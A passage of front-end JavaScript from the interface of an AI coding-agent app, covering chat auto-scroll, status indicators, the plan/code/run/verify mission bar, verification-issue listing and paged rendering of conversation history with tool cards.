        if (v.scroll.following && resized) autoScroll(v);
        else if (towardBottom && distance <= 40) {
          setChatFollow(v, true);
          autoScroll(v);
        } else if (distance > 2) pause();
      }
    }
    updateFloatIsland();
  }, { passive: true });
  wrap.addEventListener('wheel', (event) => {
    if (event.deltaY < 0 && !event.ctrlKey) pause();
    else if (event.deltaY > 0 && !event.ctrlKey && chatScrollView && chatBottom(wrap) - wrap.scrollTop <= 2) {
      autoScroll(chatScrollView, true);
    }
  }, { passive: true });
  wrap.addEventListener('pointerdown', (event) => {
    if (event.target === wrap && event.button === 0 && chatBottom(wrap) > 0
        && event.clientX >= wrap.getBoundingClientRect().right - 8) pause();
  }, { passive: true });
  wrap.addEventListener('touchmove', pause, { passive: true });
  wrap.addEventListener('keydown', (event) => {
    if (event.target !== wrap) return;
    if (['PageUp', 'ArrowUp', 'Home'].includes(event.key) || (event.key === ' ' && event.shiftKey)) pause();
    if (event.key === 'End' && chatScrollView) {
      event.preventDefault();
      autoScroll(chatScrollView, true);
    }
  });
  const observer = new ResizeObserver(() => { if (chatScrollView) autoScroll(chatScrollView); });
  observer.observe(wrap);
  observer.observe($('#threads'));
}
const countWords = (s) => { const t = (s || '').trim(); return t ? (t.match(/\S+/g) || []).length : 0; };
// A single falling water drop that lands in a small ripple (kept for chat working indicator).
function waterOrbSVG(size = 22) {
  return `<span class="water-drop" style="width:${size}px;height:${size}px" aria-hidden="true"><svg viewBox="0 0 24 24"><ellipse class="drop-ripple" cx="12" cy="20.5" rx="6" ry="1.6"/><path class="drop-body" d="M12 3.5C12 3.5 7.5 9.4 7.5 12.6a4.5 4.5 0 0 0 9 0C16.5 9.4 12 3.5 12 3.5Z"/></svg></span>`;
}
// 9-box (3x3) wavy wind-ripple status indicator for the Planning/Running mission bar pill.
function waveGridSVG(size = 16) {
  const s = Math.max(9, Math.round(size * 0.68));
  return `<span class="wave-grid" style="width:${s}px;height:${s}px" aria-hidden="true">${'<i></i>'.repeat(9)}</span>`;
}
function setWorking(v, on, label = 'Working') {
  if (on) {
    if (v.stopping) label = 'Stopping';
    // The drop, plus one quiet line: what it is doing · how long · tokens written this turn.
    if (!v.working) {
      v.working = h('div', 'working');
      v.working.setAttribute('role', 'status');
      v.working.innerHTML = waterOrbSVG(22) + '<span class="wl-label"></span><span class="wl-meta"></span>';
    }
    if (!v.started) v.started = Date.now();
    v.workLabel = label;
    v.working.title = label + '…';
    v.working.setAttribute('aria-label', label + '…');
    tickWorking(v);
    if (!v.workTimer) v.workTimer = setInterval(() => tickWorking(v), 1000);
    v.el.appendChild(v.working);
    autoScroll(v);
  } else {
    clearInterval(v.workTimer); v.workTimer = null;
    if (v.working) v.working.remove();
    v.activeFiles?.clear();
    v.recentFiles?.clear();
    if (S.current === v.id) Panels.refreshTreeMarks?.();
  }
  v.latestOrb?.setState?.(on ? 'working' : 'idle');
  if (S.current === v.id) {
    renderMissionBar(v);
    Panels.renderStatus?.();
    updateFloatIsland();
    if (!on) { const cur = $('#browserBody .bp-agent-cursor'); if (cur) cur.hidden = true; }
  }
}
function fmtElapsed(ms) { const s = Math.max(0, Math.round(ms / 1000)); return s < 60 ? `${s}s` : `${Math.floor(s / 60)}m ${String(s % 60).padStart(2, '0')}s`; }
function tickWorking(v) {
  if (!v.working || v.el.hidden) return;
  const out = Math.max(0, (v.data.usage?.output || 0) - (v.turnStartOut || 0));
  v.working.querySelector('.wl-label').textContent = (v.workLabel || 'Working') + '…';
  v.working.querySelector('.wl-meta').textContent = `${fmtElapsed(Date.now() - (v.started || Date.now()))}${out ? ` · ${fmtTok(out)} tokens` : ''}`;
  if (S.current === v.id && !$('#floatIsland')?.hidden) updateFloatIsland();
}

function collectSessionSignals(v) {
  const names = new Set();
  for (const c of v.tools?.values() || []) if (c?.name) names.add(c.name);
  for (const m of v.data?.messages || []) {
    if (m.role === 'assistant' && Array.isArray(m.content)) {
      for (const b of m.content) if (b.type === 'tool_use' && b.name) names.add(b.name);
    }
  }
  const chKeys = Object.keys(v.data?.changes || {});
  const reqs = v.data?.requirements || [];
  const lastM = v.data?.messages?.[v.data.messages.length - 1];
  const lastTxt = lastM && lastM.role === 'assistant' && Array.isArray(lastM.content) ? lastM.content.map((b) => b.text || '').join(' ') : '';
  const failed = lastTxt.startsWith(STOPPED_BY_ERROR) || lastTxt.includes(INTERRUPTED) || !!v.lastAborted;
  const hasPlan = !!(v.data?.todos?.length || v.data?.plan?.goal || ['read_file', 'glob', 'grep', 'list_dir', 'todo_write'].some((n) => names.has(n)));
  const hasCode = !!(chKeys.length || ['write_file', 'edit_file', 'multi_edit'].some((n) => names.has(n)));
  const hasRun = ['shell', 'powershell', 'start_process'].some((n) => names.has(n));
  const hasVerify = !!(reqs.length || v.browserFrame || ['browser', 'check_requirement', 'audit'].some((n) => names.has(n)));
  const curWork = v.busy ? String(v.workLabel || '') : '';
  const curStage = !v.busy ? (failed ? 'error' : 'done')
    : /browser|verify|qa/i.test(curWork) ? 'verify'
      : /run|command|test|process/i.test(curWork) ? 'run'
        : /write|edit/i.test(curWork) ? 'code'
          : 'plan';
  return { chKeys, hasPlan, hasCode, hasRun, hasVerify, failed, curStage };
}

function renderMissionBar(v) {
  const bar = $('#missionBar');
  if (!bar || getComputedStyle(bar).display === 'none') return;
  if (!v || v.id !== S.current || S.lens === 'mission' || !$('#hero')?.hidden || (!v.data.messages.length && !v.busy)) {
    bar.hidden = true;
    return;
  }
  bar.hidden = false;
  const sig = collectSessionSignals(v);
  const order = ['plan', 'code', 'run', 'verify', 'done'];
  const activeIdx = order.indexOf(sig.curStage);
  const defs = [
    ['plan', 'Plan', sig.hasPlan],
    ['code', 'Code', sig.hasCode],
    ['run', 'Run', sig.hasRun],
    ['verify', 'Verify', sig.hasVerify],
    ['done', sig.failed ? 'Stopped' : 'Done', !v.busy && !sig.failed && v.data.messages.length > 0 && !v.el?.querySelector('.md.is-streaming:not(.inline-reply .md)')],
  ];
  const phaseMap = { plan: 'Planning', code: 'Editing', run: 'Running', verify: 'Verifying', done: 'Finishing' };
  // The answer may still be typing out after the run ends: say "Writing" until it has, never "Done" early.
  const typing = !v.busy && !sig.failed && !!v.el?.querySelector('.md.is-streaming:not(.inline-reply .md)');
  const phaseKey = v.busy ? (sig.curStage || 'plan') : 'done';
  const stCls = v.busy || typing ? 'active' : sig.failed ? 'err' : 'done';
  const lblText = v.busy ? (phaseMap[phaseKey] || 'Working') : typing ? 'Writing' : (sig.failed ? 'Stopped' : 'Done');
  let totalA = 0;
  let totalD = 0;
  for (const f of sig.chKeys) {
    const ch = v.data.changes[f];
    totalA += ch?.added || 0;
    totalD += ch?.removed || 0;
  }
  const lastTurn = v.lastTurnIndex ?? (v.data.turns?.length ? v.data.turns.length - 1 : -1);
  const cntText = (sig.chKeys.length > 0 && (phaseKey === 'code' || !v.busy)) ? String(sig.chKeys.length) : '';
  const mbSig = `${v.id}|${stCls}|${lblText}|${cntText}|${sig.chKeys.length}|${totalA}|${totalD}|${lastTurn}|${sig.hasPlan}|${sig.hasCode}|${sig.hasRun}|${sig.hasVerify}`;
  if (bar.dataset.mbSig === mbSig && bar.childElementCount > 0) return;
  bar.dataset.mbSig = mbSig;
  bar.innerHTML = '';
  const stages = h('div', 'mb-stages');
  stages.title = defs.map(([k, lbl, doneFlag], idx) => {
    const isAct = v.busy && sig.curStage === k;
    const isDone = !isAct && (doneFlag || (v.busy && idx < activeIdx));
    return `${lbl}${isDone ? ' ✓' : isAct ? ' …' : ''}`;
  }).join(' · ');
  const st = h('span', `mb-stage ${stCls}`);
  const lead = v.busy
    ? ''
    : sig.failed
      ? '<svg class="mb-ic" viewBox="0 0 12 12" width="11" height="11" aria-hidden="true"><path d="M3 3l6 6M9 3l-6 6" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round"/></svg>'
      : '<svg class="mb-ic" viewBox="0 0 12 12" width="11" height="11" aria-hidden="true"><path d="M2.2 6.3 4.8 8.8 9.8 3.4" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"/></svg>';
  st.innerHTML = `${lead}<span class="mb-lbl"></span>`;
  $('.mb-lbl', st).textContent = lblText;
  if (cntText) {
    st.appendChild(h('span', 'mb-cnt mono', cntText));
  }
  stages.appendChild(st);
  const pills = h('div', 'mb-pills');
  if (sig.chKeys.length > 0) {
    const diffBtn = h('button', 'mb-act mb-diff mono');
    diffBtn.type = 'button';
    diffBtn.title = sig.chKeys.join('\n');
    const n = sig.chKeys.length;
    diffBtn.innerHTML = `<span>${n} file${n === 1 ? '' : 's'}</span><span class="add-n">+${totalA}</span><span class="del-n">−${totalD}</span>`;
    diffBtn.onclick = () => Panels.switchTab('changes');
    pills.appendChild(diffBtn);
  }
  if (!v.busy && lastTurn >= 0) {
    const rw = h('button', 'mb-act mb-rw');
    rw.type = 'button';
    rw.title = 'Rewind to before the last turn';
    rw.innerHTML = `${icon('undo', 'xs')}<span>Rewind #${lastTurn + 1}</span>`;
    rw.onclick = () => rewind(v, lastTurn);
    pills.appendChild(rw);
  }
  bar.append(stages, pills);
}

function updateFloatIsland() {
  const box = $('#floatIsland');
  if (!box) return;
  const v = currentView();
  const w = $('#threadWrap');
  if (!v || !w || S.lens === 'mission' || !$('#hero')?.hidden) { box.hidden = true; return; }
  box.hidden = v.scroll.following || chatBottom(w) - w.scrollTop <= 2;
  if (box.hidden) return;
  // Preserve the jump button and its focus when the task finishes.
  if (!box.firstElementChild) {
    box.innerHTML = `<span class="fi-activity">${waterOrbSVG(16)}<span class="fi-label"></span><span class="fi-meta mono"></span></span><button type="button" class="btn ghost sm fi-jump">${icon('arrowDown', 'xs')}<span class="fi-jump-label"></span></button><button type="button" class="btn danger sm fi-stop">${icon('square', 'xs')}Stop</button>`;
    $('.fi-jump', box).onclick = () => { const active = currentView(); if (active) autoScroll(active, true); };
    $('.fi-stop', box).onclick = () => stopCurrentRun();
  }
  const jumpLabel = $('.fi-jump-label', box);
  const jumpText = v.busy ? 'Live' : 'Jump to latest';
  if (jumpLabel.textContent !== jumpText) jumpLabel.textContent = jumpText;
  $('.fi-activity', box).hidden = !v.busy;
  $('.fi-stop', box).hidden = !v.busy;
  $('.fi-stop', box).disabled = !!v.stopping;
  if (v.busy) {
    const label = $('.fi-label', box);
    const meta = $('.fi-meta', box);
    const description = (v.workLabel || 'Working') + '…';
    const elapsed = v.started ? fmtElapsed(Date.now() - v.started) : '0s';
    if (label.textContent !== description) label.textContent = description;
    if (meta.textContent !== elapsed) meta.textContent = elapsed;
  }
}

function setLens(lens = 'default') {
  const valid = ['default', 'focus', 'studio', 'mission'];
  if (!valid.includes(lens)) lens = 'default';
  S.lens = lens;
  const b = $('#body');
  if (b) {
    b.dataset.lens = lens;
    b.style.removeProperty('--insp-custom-w');
    b.classList.remove('browser-wide');
    const wb = $('.stage-wide-btn');
    if (wb) { wb.classList.remove('on'); wb.innerHTML = icon('maximize', 'xs'); wb.title = S.activeStageTab === 'browser' ? 'Expand browser stage' : 'Expand panel'; wb.setAttribute('aria-label', wb.title); }
    if (lens === 'focus' || lens === 'studio') b.classList.remove('force-side');
  }
  $$('#lensSeg .lens-btn').forEach((btn) => btn.classList.toggle('on', btn.dataset.lens === lens));
  const isMission = lens === 'mission';
  if ($('#missionDeck')) $('#missionDeck').hidden = !isMission;
  if ($('#threadWrap')) $('#threadWrap').hidden = isMission;
  const cw = $('.composer-wrap'); if (cw) cw.hidden = isMission;
  if (isMission) {
    Panels.renderMissionDeck?.();
  } else if (lens === 'studio' && b) {
    S.userClosedInsp = false;
    b.classList.remove('no-insp');
    if (window.innerWidth <= 1280) b.classList.add('force-insp');
    $('#inspToggle')?.classList.add('on');
    if (!$('#mapBody')?.hidden) Panels.renderMap?.();
  } else if (lens === 'default' && b) {
    S.userClosedInsp = false;
    b.classList.remove('no-side', 'force-side', 'no-insp');
    if (window.innerWidth <= 1280) b.classList.add('force-insp');
    $('#inspToggle')?.classList.toggle('on', window.innerWidth <= 1280 ? b.classList.contains('force-insp') : !b.classList.contains('no-insp'));
  }
  renderMissionBar(currentView());
  updateFloatIsland();
  renderApprovalDock();
  Panels.renderStatus?.();
}

async function openSessionChanges(v) {
  if (S.current !== v.id) await openSession(v.id);
  if (S.current !== v.id) return;
  Panels.switchTab('changes');
}

function changedFilesButton(v, count) {
  const button = h('button', 'done-chip done-changes', `${count} file${count === 1 ? '' : 's'} changed`);
  button.type = 'button';
  button.setAttribute('aria-controls', 'changesBody');
  button.title = 'Open session Changes';
  button.insertAdjacentHTML('beforeend', icon('arrowRight', 'xs'));
  button.onclick = (event) => { event.stopPropagation(); openSessionChanges(v); };
  return button;
}

function openChatDetails(tab) {
  Panels.switchTab(tab);
  if (!document.body.classList.contains('details-open')) $('#inspToggle')?.click();
  else $('#inspTabs [aria-selected="true"]')?.focus();
}

function turnEvidenceChips(v, { changes = 0, browser = false, steps = [], turnIndex = null } = {}) {
  const row = h('div', 'done-chips-row');
  row.setAttribute('aria-label', 'Turn results');
  if (changes) row.appendChild(changedFilesButton(v, changes));
  if (v.turnVerification) {
    const { card, status } = v.turnVerification;
    const label = status === 'done' ? 'Verification passed' : status === 'denied' ? 'Verification blocked' : 'Verification failed';
    const button = h('button', 'done-chip done-changes', label);
    button.type = 'button';
    button.title = 'View the recorded verification result when the command ran';
    button.insertAdjacentHTML('beforeend', icon('arrowRight', 'xs'));
    button.onclick = () => {
      const group = card.el.closest('.step-group');
      group?._g?.open(true);
      card.collapse(false);
      if (chatScrollView === v) setChatFollow(v, false);
      card.el.scrollIntoView({ block: 'nearest' });
    };
    row.appendChild(button);
  }
  if (browser) row.appendChild(h('span', 'done-chip', 'Browser preview available'));
  if (steps.length) {
    const button = h('button', 'done-chip done-changes quiet-activity-link', 'Activity');
    button.type = 'button';
    button.setAttribute('aria-controls', 'activityBody');
    button.onclick = () => {
      v.selectedActivityTurn = turnIndex < v.activityTurnIndex && v.activityTurns.has(turnIndex) ? turnIndex : null;
      openChatDetails('activity');
    };
    row.appendChild(button);
  }
  if (row.childElementCount) place(v, row);
}

function focusToolCard(v, card) {
  card.el.closest('.step-group')?._g?.open(true);
  card.collapse(false);
  setChatFollow(v, false);
  card.el.scrollIntoView({ block: 'nearest' });
}

function renderVerificationStatus(v) {
  const panel = $('#verificationStatus');
  const checks = v?.data.verificationChecks || [];
  const failures = checks.filter((check) => check.failure).map((check) => ({
    ...check, label: `${check.display}: ${check.failure}`,
  }));
  const labels = new Set(failures.map(({ label }) => label));
  for (const label of v?.data.unresolvedIssues || []) {
    if (!labels.has(label)) failures.push({ label });
  }
  failures.sort((a, b) => (b.checkedAt || 0) - (a.checkedAt || 0));
  const linked = new Set(failures.map((entry) => entry.toolId).filter(Boolean));
  for (const step of [...(v?.activity || [])].reverse()) {
    if (step.ok || linked.has(step.id) || v.data.toolMeta?.[step.id]?.recovered ||
        v.tools.get(step.id)?.el.classList.contains('recovered')) continue;
    const description = step.summary || (step.name && toolInfo(step.name)[0]) || 'Tool action';
    failures.push({ label: `${step.denied ? 'Blocked' : 'Failed'} · ${description}`, toolId: step.id, activity: true });
  }
  const blockedTask = v?.data.plan?.tasks?.find?.((task) => task.status === 'blocked' || task.status === 'failed');
  if (blockedTask) failures.unshift({
    label: `Plan paused at ${blockedTask.content || blockedTask.title || 'an unfinished step'}${blockedTask.blocker ? ` · ${blockedTask.blocker}` : ''}`,
    plan: true,
  });
  const announcement = $('#verificationAnnouncement');
  const kind = failures.some((entry) => entry.activity || entry.plan) ? 'issue' : 'verification issue';
  const alert = failures.length ? `${failures.length} unresolved ${kind}${failures.length === 1 ? '' : 's'}. ${failures[0].label}` : '';
  if (announcement.textContent !== alert) announcement.textContent = alert;
  if (panel.dataset.session !== v?.id) {
    panel.open = false;
    panel.dataset.session = v?.id || '';
  }
  // Keep unresolved issues in DROPs' memory/ledger and Problems panel without cluttering the composer bar.
  panel.hidden = true;
  panel.open = false;
  if (!failures.length) return;
  $('#verificationCount').textContent = `${failures.length} unresolved`;
  const shortFirst = String(failures[0].label || '').replace(/\s+/g, ' ').trim();
  $('#verificationFirst').textContent = shortFirst.length > 48 ? `${shortFirst.slice(0, 47)}…` : shortFirst;
  $('#verificationFailures').replaceChildren(...failures.map(({ label, toolId, activity, plan }) => {
    const item = h('li');
    const card = v.tools.get(toolId);
    if (!card && !activity && !plan) { item.textContent = label; return item; }
    const link = h('button', 'ui-text-btn', label);
    link.type = 'button';
    link.onclick = () => {
      if (card) focusToolCard(v, card);
      else {
        if (activity) v.selectedActivityTurn = null;
        openChatDetails(plan ? 'plan' : 'activity');
      }
    };
    item.appendChild(link);
    return item;
  }));
}

const HISTORY_PAGE_MESSAGES = 24;
const HISTORY_EAGER_MESSAGES = 32;

function historyPages(messages, live) {
  const pages = [];
  let start = 0;
  for (let i = 1; i < messages.length; i++) {
    const message = messages[i];
    const content = message.content;
    // Keep tool calls, their results, screenshots and steering with the turn that owns them.
    const startsTurn = message.role === 'user' && !message._summary && !message._summaryAck &&
      (typeof content === 'string' || content?.some?.((block) => block.type === 'text' && !block._toolImage &&
        !String(block.text).startsWith('[User steering]') && !String(block.text).startsWith('[DROPs')));
    if (startsTurn && i - start >= HISTORY_PAGE_MESSAGES) {
      pages.push({ messages: messages.slice(start, i), start, live });
      start = i;
    }
  }
  if (start < messages.length) pages.push({ messages: messages.slice(start), start, live });
  return pages;
}

function mountHistoryPage(v, page) {
  if (page.mounted) return;
  const saved = Object.fromEntries(['latestOrb', 'tools', 'lastCard', 'lastWeb', 'turnScreenshots', 'turnVerification', 'histWrapUp', 'inlineReplies']
    .map((key) => [key, v[key]]));
  Object.assign(v, { historyTarget: page.el, latestOrb: null, tools: new Map(), lastCard: null, lastWeb: null,
    turnScreenshots: [], turnVerification: null, histWrapUp: null, inlineReplies: new Map() });
  page.el.replaceChildren();
  page.el.style.removeProperty('min-height');
  try { page.render(); }
  finally { Object.assign(v, saved, { historyTarget: null }); }
  page.mounted = true;
}

function unmountHistoryPage(page) {
  if (!page.mounted || page.el.contains(document.activeElement) ||
      page.el.contains(window.getSelection()?.anchorNode) || page.el.contains(window.getSelection()?.focusNode) || $('.img-lightbox')) return;
  const height = page.el.getBoundingClientRect().height;
  if (height > 0) page.height = height;
  page.el.style.minHeight = `${page.height}px`;
  page.el.replaceChildren(page.placeholder);
  page.mounted = false;
}

// Observe only the visible session and its split pane. Archived pages retain their measured
// height while detached so scrolling across long histories does not rebuild every message.
let historyObserver;
const historyTargets = new WeakMap();
const observedHistoryPages = new Set();
function observeHistory(v, side) {
  historyObserver ||= new IntersectionObserver((entries) => {
    for (const entry of entries) {
      const item = historyTargets.get(entry.target);
      if (!item || !observedHistoryPages.has(item.page)) continue;
      if (entry.isIntersecting) mountHistoryPage(item.view, item.page);
      else unmountHistoryPage(item.page);
    }
  }, { rootMargin: '900px 0px' });
  const wanted = new Set([...(v?.historyPages || []), ...(side?.historyPages || [])]);
  for (const page of observedHistoryPages) {
    if (wanted.has(page)) continue;
    historyObserver.unobserve(page.el);
    observedHistoryPages.delete(page);
    unmountHistoryPage(page);
  }
  for (const page of wanted) {
    if (observedHistoryPages.has(page)) continue;
    historyObserver.observe(page.el);
    observedHistoryPages.add(page);
  }
}

function restoreToolActivity(v) {
  const { activeRun, turns = [] } = v.data;
  v.activity = activeRun?.completedTools?.slice() || turns.at(-1)?.steps?.slice() || [];
  v.activityTurns = new Map();
  for (const [index, turn] of turns.entries()) {
    if (turn.steps?.length) v.activityTurns.set(index, turn.steps);
  }
  v.activityTurnIndex = turns.length - 1;
  v.selectedActivityTurn = null;
}

function renderHistory(v) {
  for (const page of v.historyPages || []) {
    historyObserver?.unobserve(page.el);
    observedHistoryPages.delete(page);
  }
  v.historyPages = [];
  v.el.innerHTML = '';
  v.latestOrb = null;
  v.inlineReplies?.clear();
  v.tools.clear();
  v.turnVerification = null;
  v.turnScreenshots = [];
  const d = v.data;
  const turnAt = new Map(d.turns.map((t, i) => [t.msgIndex, i]));
  const inlineByTurn = new Map();
  const inlineByMessage = new Map();
  for (const reply of d.inlineExchanges || []) {
    if (!inlineByTurn.has(reply.turnIndex)) inlineByTurn.set(reply.turnIndex, []);
    inlineByTurn.get(reply.turnIndex).push(reply);
  }
  for (const [index, replies] of inlineByTurn) {
    const start = d.turns[index]?.msgIndex;
    if (start == null) continue;
    const nextStart = d.turns[index + 1]?.msgIndex ?? d.messages.length;
    for (const reply of replies) {
      const offset = Number.isSafeInteger(reply.messageOffset) ? Math.max(0, reply.messageOffset) : 0;
      const position = Math.max(start, Math.min(start + offset, nextStart - 1));
      if (!inlineByMessage.has(position)) inlineByMessage.set(position, []);
      inlineByMessage.get(position).push(reply);
    }
  }
  const renderMsgs = (msgs, live, start = 0) => {
    let group = null;
    let prompt, turnIndex;
    let responseParts = [];
    let sources = [];
    const footer = () => {
      if (responseParts.length && !(v.busy && turnIndex === d.turns.length - 1)) {
        const turn = d.turns[turnIndex];
        const count = Object.keys(turn?.files || {}).length;
        turnEvidenceChips(v, { changes: count, steps: turn?.steps || [], turnIndex });
        place(v, responseFooter(v, turnIndex, responseParts, turnFooterMetrics(turn?.metrics), sources));
      }
      responseParts = [];
      sources = [];
    };
    msgs.forEach((m, mi) => {
      const inline = () => {
        if (live) for (const reply of inlineByMessage.get(start + mi) || []) renderSavedInlineReply(v, reply);
      };
      if (m._summaryAck) return;
      if (m.role === 'user') {
        const blocks = typeof m.content === 'string' ? [{ type: 'text', text: m.content }] : m.content;
        const toolResult = blocks.some((b) => b.type === 'tool_result');
        const texts = blocks.filter((b) => b.type === 'text' && !b._toolImage && !(toolResult && /^(?:\[Screenshot described by a vision model|\[an image read earlier was removed|\(The model in use cannot see images|\(The screenshot could not be described:)/.test(b.text)));
        const imgs = blocks.filter((b) => b.type === 'image' && !b._toolImage);
        const shots = blocks.filter((b) => b.type === 'image' && b._toolImage);
        if (shots.length && v.lastCard) v.lastCard.setImages(shots);
        if (m._summary) { group = null; return; }
        for (const t of texts) {
          if (t.text.startsWith('[DROPs verification guard]') || t.text.startsWith('[DROPs web contract guard]')) continue;
          if (t.text.startsWith('[DROPs report]') || t.text.startsWith('[DROPs] The turn stopped early.')) continue;
          // Internal notes DROPs added for the agent are hidden from the chat thread.
          const note = /^\[DROPs (plan|evidence check|completion guard|completion audit)\]/.exec(t.text);
          if (note) continue;
          const steer = t.text.startsWith('[User steering] ');
          if (!steer) {
            footer();
            turnIndex = live ? turnAt.get(start + mi) : undefined;
            prompt = { text: t.text, images: imgs };
            appendTurnScreenshots(v);
            v.turnVerification = null;
          }
          if (!steer && v.histWrapUp) { place(v, wrapUpCard(v, v.histWrapUp, false)); v.histWrapUp = null; }
          const user = appendUser(v, steer ? t.text.slice(16) : t.text, live && !steer ? turnAt.get(start + mi) : null, imgs, steer ? 'Steered mid-run' : null);
          if (steer) user.querySelector('.tag')?.classList.add('steer-history');
          group = null;
        }
        inline();
        return;
      }
      const content = typeof m.content === 'string' ? [{ type: 'text', text: m.content }] : Array.isArray(m.content) ? m.content : [];
      const lastActivity = content.findLastIndex((b) => isActivityBlock(b.type, b.name));
      const lastServerTool = content.findLastIndex((b) => b.type === 'server_tool_use');
      for (const [index, b] of content.entries()) {
        if (b.type === 'tool_use' && b.name === 'mark_chapter') {
          place(v, chapterEl(b.id, String(b.input?.title || 'Chapter'), String(b.input?.summary || '')));
          group = null;
          continue;
        }
        if (!group) group = makeAssistantGroup(v, false);
        if (b.type === 'text') {
          if (b.text === INTERRUPTED) { place(v, noticeEl('info', 'Stopped by you')); continue; }
          if (b.text.startsWith('[DROPs] The previous turn ended without an answer')) { place(v, noticeEl('info', 'The previous turn ended without an answer')); continue; }
          if (b.text.startsWith(STOPPED_BY_ERROR)) { place(v, noticeEl('alert', 'Stopped by an error: ' + b.text.slice(STOPPED_BY_ERROR.length).trim())); continue; }
          if (b.text.trim() === '(no response)') { group.appendChild(emptyResponseEl(v, prompt)); continue; }
          if (!b.text.trim()) continue;
          const activity = index < lastActivity || index < lastServerTool;
          const md = h('div', activity ? 'md step-note' : 'md chat-answer');
          renderMd(md, b.text, true, d.projectDir);
          (activity ? stepsHost(group) : group).appendChild(md);
          if (!activity) responseParts.push(b.text);
        } else if (b.type === 'thinking' && b.thinking) stepsHost(group).appendChild(thinkingEl(b.thinking, false));
        else if (b.type === 'tool_use') {
          if (b.name === 'todo_write') continue;
          if (b.name === 'wrap_up') { v.histWrapUp = { recap: String(b.input?.recap || ''), ask: String(b.input?.ask || ''), options: (b.input?.options || []).slice(0, 3) }; continue; }
          const meta = d.toolMeta[b.id] || { status: 'done', input: b.input };
          if (meta.screenshot) rememberScreenshot(v, meta.screenshot.label, meta.screenshot.source, meta.screenshot.comparisonId);
          const c = toolCard(v, b.id, b.name, group);
          v.lastCard = c;
          c.setSummary(meta.summary || summarize(b.name, b.input));
          if (isShellTool(b.name) || b.name === 'start_process') c.setCommand(b.input.command);
          if (b.name.startsWith('mcp__')) c.setCommand(JSON.stringify(b.input));
          if (meta.diff) c.setDiff(meta.diff);
          if (meta.diff && meta.status === 'done') v.turnVerification = null;
          if (isShellTool(b.name) || ['start_process', 'apply_patch'].includes(b.name)) v.turnVerification = null;
          if (live && b.name === 'verify_build' && meta.output && ['done', 'error', 'denied'].includes(meta.status)) {
            v.turnVerification = { card: c, status: meta.status };
          }
          if (b.name === 'task') { (meta.steps || []).forEach((s) => c.addStep(s)); if (meta.output) c.setReport(meta.output); }
          else if (meta.output && !(meta.diff && meta.status === 'done')) c.setOutput(meta.output);
          if (meta.sources) { c.setSources(meta.sources); sources.push(...meta.sources); }
          c.setStatus(meta.status === 'running' || meta.status === 'waiting' ? 'error' : meta.status);
          c.setDuration(meta.durationMs);
          if (meta.recovered) c.el.classList.add('recovered');
          c.collapse(true);
        } else if (b.type === 'server_tool_use') {
          const c = toolCard(v, b.id, b.name, group);
          c.setSummary(b.input?.query || b.input?.url || ''); c.setStatus('done'); c.collapse(true);
          v.lastWeb = c;
        } else if (b.type === 'web_search_tool_result' && Array.isArray(b.content)) {
          v.lastWeb?.setSources(b.content.slice(0, 8));
          sources.push(...b.content);
        }
      }
      inline();
    });
    footer();
  };
  const archive = d.archive || [];
  const pages = [...historyPages(archive, false), ...historyPages(d.messages, true)];
  const last = pages.at(-1);
  const orphanReplies = [...inlineByTurn].filter(([index]) => d.turns[index]?.msgIndex == null).flatMap(([, replies]) => replies);
  if (archive.length + d.messages.length > HISTORY_EAGER_MESSAGES && pages.length > 1) {
    for (const chunk of pages.slice(0, -1)) {
      const el = h('section', 'history-page');
      const placeholder = h('button', 'btn ghost sm history-placeholder', 'Show earlier messages');
      placeholder.type = 'button';
      const chapters = chunk.messages.flatMap((msg) => Array.isArray(msg.content) ? msg.content.filter((block) =>
        block.type === 'tool_use' && block.name === 'mark_chapter').map((block) =>
        ({ id: block.id, title: String(block.input?.title || 'Chapter') })) : []);
      const page = { el, placeholder, chapters, messages: chunk.messages, mounted: false, height: Math.max(150, chunk.messages.length * 90), render: () => {
        renderMsgs(chunk.messages, chunk.live, chunk.start);
        appendTurnScreenshots(v);
        if (v.histWrapUp) place(v, wrapUpCard(v, v.histWrapUp, false));
      } };
      el.style.minHeight = `${page.height}px`;
      placeholder.onclick = () => {
        mountHistoryPage(v, page);
        const focus = el.querySelector('button, a, summary') || el;
        if (focus === el) el.tabIndex = -1;
        focus.focus({ preventScroll: true });
      };
      el.appendChild(placeholder);
      v.historyPages.push(page);
      historyTargets.set(el, { view: v, page });
      place(v, el);
    }
    if (last.live) for (const reply of orphanReplies) renderSavedInlineReply(v, reply);
    renderMsgs(last.messages, last.live, last.start);
    if (!last.live) for (const reply of orphanReplies) renderSavedInlineReply(v, reply);
  } else {
    if (archive.length) renderMsgs(archive, false);
    for (const reply of orphanReplies) renderSavedInlineReply(v, reply);
    renderMsgs(d.messages, true);
  }
  if (!v.busy) appendTurnScreenshots(v);
  // The last turn's next-step box stays usable after a reload.
  if (v.histWrapUp) { place(v, wrapUpCard(v, v.histWrapUp, !v.busy)); v.histWrapUp = null; }
  if (d.messages.length) maybePlanCta(v);
  for (const row of Array.from(v.el.children).slice(0, -12)) {
    if (!row.classList.contains('history-page')) row.classList.add('history-row');
  }
  if (v.id === S.current || v.id === S.split) observeHistory(currentView(), S.views.get(S.split));
}

async function findInConversation(v) {
  const query = await promptText('Find in conversation', 'Search messages and replies', v.chatQuery || '', 'Find');
  if (!query || S.current !== v.id) return;
  const needle = query.toLocaleLowerCase();
  v.chatQuery = query;
  const textOf = (message) => typeof message.content === 'string' ? message.content :
    (message.content || []).filter((block) => block.type === 'text').map((block) => block.text).join('\n');
  const pages = (v.historyPages || []).filter((page) => page.messages.some((message) => textOf(message).toLocaleLowerCase().includes(needle)));
  const matchesIn = (node) => [...node.querySelectorAll('.bubble, .chat-answer, .inline-reply > .md')]
    .filter((element) => element.textContent.toLocaleLowerCase().includes(needle));
  const latest = matchesIn(v.el).filter((element) => !element.closest('.history-page'));
  const targets = [...pages, ...latest];
  if (!targets.length) { toast('No matching message in this conversation.'); return; }
  v.chatMatchIndex = v.lastChatNeedle === needle ? (v.chatMatchIndex + 1) % targets.length : 0;
  v.lastChatNeedle = needle;
  const target = targets[v.chatMatchIndex];
  if (target.el) mountHistoryPage(v, target);
  const found = target.el ? matchesIn(target.el)[0] || target.el : target;
  setChatFollow(v, false);
  found.tabIndex = -1;
  found.focus({ preventScroll: true });
  found.scrollIntoView({ block: 'center' });
  toast(`Match ${v.chatMatchIndex + 1} of ${targets.length}`);
}

function createInlineReply(prompt, images, streaming = true) {
  const wrap = h('div', 'msg msg-assistant inline-reply');
  const md = h('div', streaming ? 'md is-streaming' : 'md');
  const waiting = h('div', 'reply-typing');
